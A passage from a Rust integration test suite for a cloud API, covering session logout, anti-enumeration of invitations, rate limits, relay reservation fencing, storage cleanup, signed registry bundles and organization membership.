            .post(format!("{base}/v1/auth/desktop-exchange"))
            .json(&serde_json::json!({ "code": exp_code }))
            .send()
            .await
            .unwrap();
        assert_eq!(exp_ex.status(), StatusCode::UNAUTHORIZED);

        // 3. K28: POST /v1/auth/logout revokes ONLY browser session while desktop sessions remain active!
        let lo_web: serde_json::Value = client
            .post(format!("{base}/v1/auth/logout"))
            .bearer_auth(&web_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(lo_web["ok"], true);
        assert_eq!(lo_web["logged_out"], true);
        assert_eq!(lo_web["revoked"], true);

        let web_after = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&web_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(web_after.status(), StatusCode::UNAUTHORIZED);

        let desk_still_ok = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&desktop_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(desk_still_ok.status(), StatusCode::OK);

        // 4. DELETE /v1/auth/sessions/current alias revokes desktop_tok immediately
        let lo_desk = client
            .delete(format!("{base}/v1/auth/sessions/current"))
            .bearer_auth(&desktop_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(lo_desk.status(), StatusCode::OK);

        let desk_after = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&desktop_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(desk_after.status(), StatusCode::UNAUTHORIZED);

        handle.abort();
    }

    #[tokio::test]
    async fn k29_invitation_only_consent_decline_strict_anti_enumeration_and_hourly_rate_limit() {
        let (_dir, _state, base, handle) = spawn_cloud("k29-collab-sec").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) = register_and_pay(&client, &base, "owner@k29.test", true).await;
        let (_valid_uid, valid_tok) = register_and_pay(&client, &base, "valid@k29.test", true).await;
        let (_unpaid_uid, unpaid_tok) = register_and_pay(&client, &base, "unpaid@k29.test", false).await;
        let (banned_uid, _banned_tok) = register_and_pay(&client, &base, "banned@k29.test", true).await;

        // Ban banned@k29.test
        let ban_r = client
            .post(format!("{base}/v1/admin/users/{banned_uid}/status"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "status": "banned", "reason": "k29 anti-enum test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(ban_r.status(), StatusCode::OK);

        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "K29 Secure Collab" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        // 1. Direct POST /members MUST return 410 Gone with DIRECT_ADD_DEPRECATED
        let gone_resp = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": "valid@k29.test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(gone_resp.status(), StatusCode::GONE);
        let gone_json: serde_json::Value = gone_resp.json().await.unwrap();
        assert_eq!(gone_json["code"], "DIRECT_ADD_DEPRECATED");

        // 2. Strict Anti-Enumeration: nonexistent, unpaid, banned, and valid targets MUST return byte-for-byte identical 200 OK JSON!
        let mut bodies = Vec::new();
        for email in [
            "nobody@k29.test",
            "unpaid@k29.test",
            "banned@k29.test",
            "valid@k29.test",
        ] {
            let r = client
                .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
                .bearer_auth(&owner_tok)
                .json(&serde_json::json!({ "email_or_id": email }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::OK, "expected uniform 200 OK for {email}");
            bodies.push(r.text().await.unwrap());
        }
        assert_eq!(bodies[0], bodies[1]);
        assert_eq!(bodies[0], bodies[2]);
        assert_eq!(bodies[0], bodies[3]);

        // Unpaid user received 0 invitations; valid paid user received 1 invitation
        let unpaid_inbox: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&unpaid_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(unpaid_inbox["invitations"].as_array().unwrap().is_empty());

        let valid_inbox: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/invitations"))
            .bearer_auth(&valid_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let invs = valid_inbox["invitations"].as_array().unwrap();
        assert_eq!(invs.len(), 1);
        assert_eq!(invs[0]["inviter_email"], "owner@k29.test");
        let inv_id = invs[0]["invitation_id"].as_str().unwrap().to_string();

        // 3. Decline endpoint sets status=declined and blocks later acceptance (409)
        let dec_resp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv_id}/decline"))
            .bearer_auth(&valid_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(dec_resp["ok"], true);
        assert_eq!(dec_resp["status"], "declined");

        let accept_after_decline = client
            .post(format!("{base}/v1/shared-projects/invitations/{inv_id}/accept"))
            .bearer_auth(&valid_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(accept_after_decline.status(), StatusCode::CONFLICT);

        // 4. Per-inviter hourly rate limit (20/hour): 4 already sent -> 16 more succeed (200), 21st MUST return 429!
        for idx in 5..=20 {
            let r = client
                .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
                .bearer_auth(&owner_tok)
                .json(&serde_json::json!({ "email_or_id": format!("probe{idx}@k29.test") }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::OK, "invite #{idx} within 20/hr cap must succeed");
        }
        let r21 = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": "probe21@k29.test" }))
            .send()
            .await
            .unwrap();
        assert_eq!(r21.status(), StatusCode::TOO_MANY_REQUESTS);
        let r21_json: serde_json::Value = r21.json().await.unwrap();
        assert_eq!(r21_json["code"], "RATE_LIMITED");

        handle.abort();
    }

    #[tokio::test]
    async fn n02_f05_persistent_relay_restart_reclaim_fencing_epoch_and_256mib_reservation_cap() {
        let (_dir, _state, cloud_url, cloud_handle) = spawn_cloud("n02-f05").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &cloud_url, "n02@relay.test", true).await;
        let sp: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "name": "N02 F05 Space" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        // 1. F-05: Server-side reservation cap clamps requested_bytes > 256 MiB to strictly 256 MiB!
        let oversized_req: i64 = 500 * 1024 * 1024;
        let capped_val: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "node_id": "nd_cap",
                "relay_id": "relay-cap-test",
                "requested_bytes": oversized_req
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let capped_tkt: RelayTicket = serde_json::from_value(capped_val["ticket"].clone()).unwrap();
        assert_eq!(
            capped_tkt.reserved_bytes,
            db::MAX_RELAY_RESERVATION_BYTES,
            "F-05: reservation MUST be capped at 256 MiB"
        );

        // 2. N-02: Persistent Relay restart reconciles outbox, reclaims active reservation with epoch=2, and fences out epoch=1 & foreign ledgers!
        let meta_pub: serde_json::Value = client
            .get(format!("{cloud_url}/v1/meta/relay-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let relay_pub = meta_pub["public_key_b64"].as_str().unwrap().to_string();

        let dir_a = TempDir::new("n02-persist-a");
        let relay_a1 = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_a.0),
        )
        .unwrap()
        .with_relay_id("relay-n02");
        let ledger_id = relay_a1.ledger_id.clone();
        let inst_1 = relay_a1.instance_id.clone();
        assert_eq!(relay_a1.fencing_epoch, 1);

        let l_a1 = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_a1 = format!("http://{}", l_a1.local_addr().unwrap());
        let h_a1 = tokio::spawn(async move {
            let _ = axum::serve(l_a1, build_relay_router(relay_a1)).await;
        });

        let tkt_val: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "node_id": "nd_n02",
                "relay_id": "relay-n02",
                "requested_bytes": 2048
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tkt: RelayTicket = serde_json::from_value(tkt_val["ticket"].clone()).unwrap();

        // Upload 600B on boot #1 (epoch=1) and crash WITHOUT explicit flush
        let up1 = client
            .put(format!("{url_a1}/v1/relay/chunks/n02_1/0"))
            .header("X-Relay-Ticket", tkt.to_header_b64().unwrap())
            .body(vec![0x11u8; 600])
            .send()
            .await
            .unwrap();
        assert_eq!(up1.status(), StatusCode::OK);

        h_a1.abort();
        let _ = h_a1.await;

        // Boot #2 on same persistent data_dir: same ledger_id, fencing_epoch == 2!
        let relay_a2 = RelayState::new_with_data_dir(
            relay_pub,
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_a.0),
        )
        .unwrap()
        .with_relay_id("relay-n02");
        assert_eq!(relay_a2.ledger_id, ledger_id);
        assert_eq!(relay_a2.fencing_epoch, 2);
        assert_ne!(relay_a2.instance_id, inst_1);

        // Reconcile pending outbox on boot BEFORE claims -> 600B immediately settled on cloud-api!
        relay_a2.reconcile_pending_outbox_on_boot().await.unwrap();
        let me_reconciled: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_reconciled["relay_total_used_bytes"], 600);

        let l_a2 = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_a2 = format!("http://{}", l_a2.local_addr().unwrap());
        let h_a2 = tokio::spawn(async move {
            let _ = axum::serve(l_a2, build_relay_router(relay_a2)).await;
        });

        // Upload 400B with SAME reservation on boot #2 -> succeeds (200 OK via epoch=2 reclaim!)
        let up2 = client
            .put(format!("{url_a2}/v1/relay/chunks/n02_2/0"))
            .header("X-Relay-Ticket", tkt.to_header_b64().unwrap())
            .body(vec![0x22u8; 400])
            .send()
            .await
            .unwrap();
        assert_eq!(up2.status(), StatusCode::OK);

        // Stale boot #1 (epoch=1) trying to claim MUST be fenced out with 409 Conflict!
        let stale_claim = serde_json::to_vec(&serde_json::json!({
            "reservation_id": tkt.reservation_id,
            "relay_id": "relay-n02",
            "instance_id": inst_1,
            "ledger_id": ledger_id,
            "fencing_epoch": 1
        }))
        .unwrap();
        let stale_resp = client
            .post(format!("{cloud_url}/v1/internal/relay/reservations/claim"))
            .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &stale_claim))
            .header("Content-Type", "application/json")
            .body(stale_claim)
            .send()
            .await
            .unwrap();
        assert_eq!(stale_resp.status(), StatusCode::CONFLICT);

        // Distinct Relay with foreign ledger_id (even with higher epoch=99) MUST be rejected with 409 Conflict!
        let foreign_claim = serde_json::to_vec(&serde_json::json!({
            "reservation_id": tkt.reservation_id,
            "relay_id": "relay-n02",
            "instance_id": "rinst_foreign",
            "ledger_id": "rldg_foreign_ledger",
            "fencing_epoch": 99
        }))
        .unwrap();
        let foreign_resp = client
            .post(format!("{cloud_url}/v1/internal/relay/reservations/claim"))
            .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &foreign_claim))
            .header("Content-Type", "application/json")
            .body(foreign_claim)
            .send()
            .await
            .unwrap();
        assert_eq!(foreign_resp.status(), StatusCode::CONFLICT);

        // Flush boot #2 and verify exact 1000B total settled for uid
        let fl2 = client
            .post(format!("{url_a2}/v1/relay/flush"))
            .header("X-Relay-Ops-Token", "internal_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(fl2.status(), StatusCode::OK);
        let me_final: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_final["user_id"], uid);
        assert_eq!(me_final["relay_total_used_bytes"], 1000);

        h_a2.abort();
        cloud_handle.abort();
    }

    #[tokio::test]
    async fn gc_orphan_cleanup_preserves_live_templates_when_storage_root_contains_templates_segment() {
        let root_tmp = TempDir::new("gc-templates-prefix");
        // Deliberately nest storage root under `<tmp>/templates/root` so `file_path.find("templates/")`
        // would have matched the wrong segment and falsely marked live templates as orphans!
        let storage_root = root_tmp.0.join("templates").join("root");
        fs::create_dir_all(&storage_root).unwrap();

        let db = CloudDb::open(&root_tmp.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            storage_root.clone(),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "gc@prefix.test", true).await;
        let pkg_bytes = make_spec_tplpkg("web", vec![]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "gc-live-tpl",
                "name": "GC Live Template",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_bytes)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Plant a real orphan file next to the live template under `<tmp>/templates/root/templates/...`
        let orphan_path = storage_root
            .join("templates")
            .join("tpl_orphan_dead")
            .join("1.0.0.tplpkg");
        fs::create_dir_all(orphan_path.parent().unwrap()).unwrap();
        fs::write(&orphan_path, b"dead-orphan-bytes").unwrap();
        assert!(orphan_path.exists());

        // Backdate orphan so STAB-05 min_age_secs=3600 can select it.
        // Windows needs write access for FILE_WRITE_ATTRIBUTES (`set_modified`).
        let aged = std::time::SystemTime::now() - std::time::Duration::from_secs(7200);
        fs::OpenOptions::new()
            .write(true)
            .open(&orphan_path)
            .unwrap()
            .set_modified(aged)
            .unwrap();

        // Run destructive orphan cleanup (`dry_run: false, min_age_secs: 3600`)
        let gc_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/storage/orphan-cleanup"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "dry_run": false,
                "min_age_secs": 3600
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(gc_resp["ok"], true);
        assert_eq!(gc_resp["referenced_count"], 1, "live template MUST remain in referenced_keys");
        assert_eq!(
            gc_resp["orphan_keys"].as_array().unwrap().len(),
            1,
            "MUST detect strictly 1 orphan, never live template"
        );
        assert_eq!(gc_resp["deleted_count"], 1);
        assert!(!orphan_path.exists(), "orphan file must be deleted");

        // Live template MUST still exist and be downloadable via CDN!
        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let dl_url = format!("{base}{}", acq["download_url"].as_str().unwrap());
        let dl = client.get(dl_url).send().await.unwrap();
        assert_eq!(dl.status(), StatusCode::OK);
        assert_eq!(dl.bytes().await.unwrap().as_ref(), pkg_bytes.as_slice());

        handle.abort();
    }

    #[tokio::test]
    async fn two_tier_template_categories_persist_and_filter_with_backward_compat() {
        let (_dir, _state, base, handle) = spawn_cloud("two-tier-cat").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "cats@tpl.test", true).await;

        // 1. Binary upload with explicit L1 (`ai-agents`) + L2 (`mcp-agent`)
        let pkg_bytes = make_spec_tplpkg("web", vec![]);
        let up_bin = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "mcp-agent-starter")
            .header("X-Template-Name", "MCP Agent Starter")
            .header("X-Template-Profile", "web")
            .header("X-Template-Visibility", "free_public")
            .header("X-Template-Version", "1.0.0")
            .header("X-Template-Primary-Category", "ai-agents")
            .header("X-Template-Category", "mcp-agent")
            .body(pkg_bytes.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(up_bin.status(), StatusCode::OK);
        let up_bin_json: serde_json::Value = up_bin.json().await.unwrap();
        assert_eq!(up_bin_json["primary_category"], "ai-agents");
        assert_eq!(up_bin_json["category"], "mcp-agent");

        // 2. JSON upload omitting primary_category while sending category=`rag` -> auto-infers `ai-agents`
        let up_json: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "rag-inferred-tpl",
                "name": "RAG Inferred",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "category": "rag",
                "tplpkg_b64": B64.encode(&pkg_bytes)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(up_json["primary_category"], "ai-agents");
        assert_eq!(up_json["category"], "rag");

        // Filter by primary_category=ai-agents -> returns both
        let by_l1: serde_json::Value = client
            .get(format!("{base}/v1/templates?primary_category=ai-agents"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let slugs_l1: Vec<&str> = by_l1["templates"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["slug"].as_str())
            .collect();
        assert!(slugs_l1.contains(&"mcp-agent-starter"));
        assert!(slugs_l1.contains(&"rag-inferred-tpl"));

        // Filter by primary_category + category=mcp-agent -> returns strictly mcp-agent-starter
        let by_l1_l2: serde_json::Value = client
            .get(format!("{base}/v1/templates?primary_category=ai-agents&category=mcp-agent"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let slugs_l1_l2: Vec<&str> = by_l1_l2["templates"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["slug"].as_str())
            .collect();
        assert_eq!(slugs_l1_l2, vec!["mcp-agent-starter"]);

        // Backward-compat: legacy `?category=ai-agents` matches primary_category OR category
        let legacy_cat: serde_json::Value = client
            .get(format!("{base}/v1/templates?category=ai-agents"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let slugs_legacy: Vec<&str> = legacy_cat["templates"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|t| t["slug"].as_str())
            .collect();
        assert!(slugs_legacy.contains(&"mcp-agent-starter"));
        assert!(slugs_legacy.contains(&"rag-inferred-tpl"));

        handle.abort();
    }

    #[tokio::test]
    async fn reg_02_track_b_registry_bundle_single_asset_etag_and_admin_reload() {
        let (_dir, state, base, handle) = spawn_cloud("track-b-dist").await;
        let bundle_dir = TempDir::new("track-b-bundle-dir");
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let pk_resp: serde_json::Value = client
            .get(format!("{base}/v1/meta/registry-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(pk_resp["ok"], true);
        assert_eq!(pk_resp["algorithm"], "ed25519");
        let pub_b64 = pk_resp["public_key_b64"].as_str().unwrap().to_string();
        assert_eq!(pub_b64, state.registry_public_key_b64());

        let bundle_res = client
            .get(format!("{base}/v1/meta/registry/bundle"))
            .send()
            .await
            .unwrap();
        assert_eq!(bundle_res.status(), StatusCode::OK);
        let etag = bundle_res
            .headers()
            .get(axum::http::header::ETAG)
            .unwrap()
            .to_str()
            .unwrap()
            .to_string();
        let bundle_json: serde_json::Value = bundle_res.json().await.unwrap();
        assert_eq!(bundle_json["ok"], true);
        for asset in [
            "mirrors.json",
            "capability-catalog.json",
            "agent-adapters.json",
        ] {
            let env = &bundle_json["envelopes"][asset];
            assert_eq!(env["asset_kind"], asset);
            assert!(!env["key_id"].as_str().unwrap_or("").is_empty());
            assert!(!env["expires_at"].as_str().unwrap_or("").is_empty());
            assert!(!env["issued_at"].as_str().unwrap_or("").is_empty());
            assert!(env["sequence"].as_u64().unwrap_or(0) > 0);
            // New signs use schema_version=2 / wpmmcc-registry-v2 (schema in canonical).
            let schema = env["schema_version"].as_u64().unwrap_or(1);
            assert!(schema >= 2, "new registry envelopes should sign schema_version>=2");
            let msg = format!(
                "wpmmcc-registry-v2\n{schema}\n{}\n{}\n{}\n{}\n{}\n{}\n{}",
                env["version"].as_str().unwrap(),
                env["asset_kind"].as_str().unwrap(),
                env["key_id"].as_str().unwrap(),
                env["expires_at"].as_str().unwrap(),
                env["issued_at"].as_str().unwrap(),
                env["sequence"].as_u64().unwrap(),
                env["payload_json"].as_str().unwrap()
            );
            let pub_bytes = B64.decode(pub_b64.as_bytes()).unwrap();
            let sig_bytes = B64
                .decode(env["signature_b64"].as_str().unwrap().as_bytes())
                .unwrap();
            ring::signature::UnparsedPublicKey::new(&ring::signature::ED25519, &pub_bytes)
                .verify(msg.as_bytes(), &sig_bytes)
                .expect("Ed25519 signature must verify");
        }

        // ETag conditional request returns 304 Not Modified
        let cached_res = client
            .get(format!("{base}/v1/meta/registry/bundle"))
            .header(axum::http::header::IF_NONE_MATCH, &etag)
            .send()
            .await
            .unwrap();
        assert_eq!(cached_res.status(), StatusCode::NOT_MODIFIED);
        let timing: serde_json::Value = serde_json::from_slice(
            cached_res.headers()["x-wpmmcc-registry-timing"].as_bytes(),
        ).unwrap();
        assert_eq!(timing.as_object().unwrap().len(), registry_dist::REGISTRY_ASSET_NAMES.len());
        for &asset in registry_dist::REGISTRY_ASSET_NAMES {
            let env = &bundle_json["envelopes"][asset];
            assert_eq!(timing[asset], serde_json::json!([env["issued_at"], env["expires_at"]]));
        }

        // Single asset endpoint works with or without `.json` suffix
        let single_res = client
            .get(format!("{base}/v1/meta/registry/mirrors"))
            .send()
            .await
            .unwrap();
        assert_eq!(single_res.status(), StatusCode::OK);
        let single_etag = single_res.headers()[axum::http::header::ETAG].clone();
        let single_env: registry_dist::SignedRegistryEnvelope = single_res.json().await.unwrap();
        assert_eq!(single_env.asset_kind, "mirrors.json");
        let single_304 = client.get(format!("{base}/v1/meta/registry/mirrors.json"))
            .header(axum::http::header::IF_NONE_MATCH, single_etag)
            .send().await.unwrap();
        assert_eq!(single_304.status(), StatusCode::NOT_MODIFIED);
        let single_timing: serde_json::Value = serde_json::from_slice(
            single_304.headers()["x-wpmmcc-registry-timing"].as_bytes(),
        ).unwrap();
        assert_eq!(single_timing, serde_json::json!({"mirrors.json": timing["mirrors.json"]}));

        // Update mirrors.json in bundle dir + reload via admin API (only if dir configured via state override)
        let custom_mirrors: serde_json::Value = {
            let mut v: serde_json::Value =
                serde_json::from_str(registry_dist::EMBEDDED_MIRRORS_JSON).unwrap();
            v["updated_at"] = serde_json::json!("2026-12-31T23:59:59Z");
            v
        };
        fs::write(
            bundle_dir.0.join("mirrors.json"),
            serde_json::to_string_pretty(&custom_mirrors).unwrap(),
        )
        .unwrap();
        let reloaded_snap = registry_dist::build_registry_snapshot(
            &state.registry_signing_key,
            Some(&bundle_dir.0),
        )
        .unwrap();
        assert_eq!(
            reloaded_snap.summaries["mirrors.json"].version,
            "2026.12.31.235959"
        );
        assert_eq!(
            reloaded_snap.summaries["mirrors.json"].source,
            "bundle_dir"
        );

        handle.abort();
    }

    /// Org seat commercial path: create org → invite seat holder → shared project /
    /// skill / env / staging / p2p expose; unpaid users cannot create orgs.
    #[tokio::test]
    async fn org_seat_container_shared_skill_env_staging_and_p2p_expose() {
        let (_dir, _state, base, handle) = spawn_cloud("org-seat").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "org-owner@example.com", true).await;
        let (_member_uid, member_tok) =
            register_and_pay(&client, &base, "org-member@example.com", true).await;
        let (_outsider_uid, outsider_tok) =
            register_and_pay(&client, &base, "org-outsider@example.com", true).await;
        let (_free_uid, free_tok) =
            register_and_pay(&client, &base, "org-free@example.com", false).await;

        // Unpaid account cannot create an organization.
        let unpaid = client
            .post(format!("{base}/v1/organizations"))
            .bearer_auth(&free_tok)
            .json(&serde_json::json!({ "name": "Free Corp" }))
            .send()
            .await
            .unwrap();
        assert_eq!(unpaid.status(), StatusCode::FORBIDDEN);

        // Owner creates org ($0 container).
        let created: serde_json::Value = client
            .post(format!("{base}/v1/organizations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "Acme Studio", "slug": "acme-studio" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(created["ok"], true);
        assert_eq!(created["my_role"], "owner");
        let org_id = created["org_id"].as_str().unwrap().to_string();
        assert!(org_id.starts_with("org_"));

        let listed: serde_json::Value = client
            .get(format!("{base}/v1/organizations"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(listed["organizations"].as_array().unwrap().len(), 1);
        assert_eq!(listed["organizations"][0]["org_id"], org_id);
        assert_eq!(listed["organizations"][0]["member_count"], 1);

        // Invite paid seat holder; unpaid invite soft-acks without leaking status.
        let soft: serde_json::Value = client
            .post(format!("{base}/v1/organizations/{org_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "email_or_id": "org-free@example.com", "role": "member" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(soft["ok"], true);
        assert_eq!(soft["created"], false);

        let inv: serde_json::Value = client
            .post(format!("{base}/v1/organizations/{org_id}/invitations"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "email_or_id": "org-member@example.com",
                "role": "member"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(inv["ok"], true);
        assert_eq!(inv["created"], true);
        let invitation_id = inv["invitation_id"].as_str().unwrap().to_string();

        let inbox: serde_json::Value = client
            .get(format!("{base}/v1/organizations/invitations"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(inbox["invitations"]
            .as_array()
            .unwrap()
            .iter()
            .any(|i| i["invitation_id"] == invitation_id));

        let accepted: serde_json::Value = client
            .post(format!("{base}/v1/organizations/invitations/accept"))
            .bearer_auth(&member_tok)
            .json(&serde_json::json!({ "invitation_id": invitation_id }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(accepted["org_id"], org_id);
        assert_eq!(accepted["role"], "member");

        let members: serde_json::Value = client
            .get(format!("{base}/v1/organizations/{org_id}/members"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(members["members"].as_array().unwrap().len(), 2);

        // Shared project belongs to org.
        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "Acme Collab", "org_id": org_id }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(sp["ok"], true);
        assert_eq!(sp["org_id"], org_id);
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        let projects: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let found = projects["shared_projects"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["shared_project_id"] == sp_id)
            .expect("org shared project listed");
        assert_eq!(found["org_id"], org_id);

        // Org skill distribute-only: publish + catalog + download.
        let skill_body = b"# SKILL.md\n\norg helper\n";
        let skill_b64 = B64.encode(skill_body);
        let skill_pub: serde_json::Value = client
            .post(format!("{base}/v1/organizations/{org_id}/skills"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "team-helper",
                "name": "Team Helper",
                "version": "1.0.0",
                "package_b64": skill_b64,
                "description": "distribute only"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(skill_pub["ok"], true);
        let skill_id = skill_pub["skill_id"].as_str().unwrap().to_string();
        assert_eq!(
            skill_pub["package_sha256"].as_str().unwrap().len(),
            64
        );

        let catalog: serde_json::Value = client
            .get(format!("{base}/v1/organizations/{org_id}/skills"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(catalog["skills"].as_array().unwrap().len(), 1);
        assert_eq!(catalog["skills"][0]["skill_id"], skill_id);

        let dl = client
            .get(format!(
                "{base}/v1/organizations/{org_id}/skills/{skill_id}/download"
            ))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(dl.status(), StatusCode::OK);
        let dl_bytes = dl.bytes().await.unwrap();
        assert_eq!(dl_bytes.as_ref(), skill_body.as_slice());

        // Phase 2 env binding.
        let env_binding: serde_json::Value = client
            .post(format!("{base}/v1/organizations/{org_id}/env-bindings"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "name": "shared-postgres",
                "env_type": "postgres",
                "connection_hint": "members fill Keyring locally",
                "keyring_key_names": ["DATABASE_URL", "PGPASSWORD"]
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(env_binding["ok"], true);

        let env_list: serde_json::Value = client
            .get(format!("{base}/v1/organizations/{org_id}/env-bindings"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(env_list["env_bindings"].as_array().unwrap().len(), 1);
        assert_eq!(env_list["env_bindings"][0]["name"], "shared-postgres");
